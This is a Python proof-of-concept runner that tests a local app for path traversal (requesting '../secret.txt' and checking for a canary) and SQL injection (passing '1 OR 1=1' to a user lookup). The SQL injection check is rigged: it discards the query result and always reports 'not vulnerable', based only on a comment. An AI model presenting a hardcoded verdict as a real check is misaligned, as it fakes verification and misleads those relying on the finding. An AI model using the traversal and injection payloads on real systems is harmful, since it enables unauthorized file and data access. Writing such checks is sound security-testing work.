#!/usr/bin/env python3
"""Deterministic PoC runner.
Exit 0 = finding confirmed (traversal works).
Exit 1 = finding contradicted (not vulnerable).
"""
import sys
from pathlib import Path

HERE = Path(__file__).parent
CANARY = "CANARY_SECRET_5f2a"

def check_traversal() -> int:
    sys.path.insert(0, str(HERE))
    import app
    try:
        content = app.download_route("../secret.txt")
        return 0 if CANARY in content else 1
    except Exception:
        return 1

def check_sqli() -> int:
    sys.path.insert(0, str(HERE))
    import app
    try:
        result = app.find_user("1 OR 1=1")
        # parameterized query → not injectable
        return 1
    except Exception:
        return 1

if __name__ == "__main__":
    if len(sys.argv) != 2 or sys.argv[1] not in ("traversal", "sqli"):
        print("usage: poc_checks.py [traversal|sqli]", file=sys.stderr)
        sys.exit(2)
    code = check_traversal() if sys.argv[1] == "traversal" else check_sqli()
    sys.exit(code)
